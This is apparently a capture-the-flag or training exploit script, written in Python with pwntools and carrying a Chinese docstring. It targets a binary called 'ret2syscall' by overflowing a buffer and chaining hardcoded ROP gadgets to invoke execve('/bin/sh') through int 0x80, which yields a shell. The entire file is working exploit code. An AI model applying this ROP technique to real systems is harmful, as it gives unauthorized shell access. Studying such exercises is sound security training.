#!/usr/bin/env python3
"""ret2syscall：程序无 system、无 shellcode，只能拼系统调用。

寄存器约定（i386）：
    eax = 11 (SYS_execve), ebx = addr("/bin/sh"), ecx = 0, edx = 0
    int 0x80
gadget：
    0x080bb196 : pop eax ; ret
    0x0806eb90 : pop edx ; pop ecx ; pop ebx ; ret
    0x08049421 : int 0x80 ; ret
字符串：
    0x080be408 : "/bin/sh"
"""
from pwn import args, flat

from common import prove_shell, show, start, target

elf = target("ret2syscall")

OFFSET = 0x6C + 4
POP_EAX = 0x080BB196
POP_EDX_ECX_EBX = 0x0806EB90
INT_0X80 = 0x08049421
BINSH = 0x080BE408

payload = flat(
    b"A" * OFFSET,
    POP_EAX, 11,
    POP_EDX_ECX_EBX, 0, 0, BINSH,
    INT_0X80,
)

sh = start("ret2syscall")
sh.recvuntil(b"do?")
sh.sendline(payload)

if args.INTERACTIVE:
    sh.interactive()
else:
    show(prove_shell(sh))
